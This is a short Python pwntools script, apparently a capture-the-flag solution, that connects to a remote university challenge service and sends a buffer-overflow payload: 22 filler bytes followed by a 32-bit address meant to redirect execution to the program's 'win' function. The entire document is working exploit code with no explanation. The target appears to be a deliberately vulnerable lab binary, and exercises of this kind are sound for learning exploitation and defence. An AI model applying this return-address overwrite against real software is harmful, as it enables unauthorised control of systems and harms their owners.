from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25154

io = remote(HOST, PORT)

banner = io.recvuntil(b"You win this game if you are able to call the function win.")

payload = b"A"*22 + p32(0x80486f1)

io.sendline(payload)

response = io.recvall().decode()

print(response)
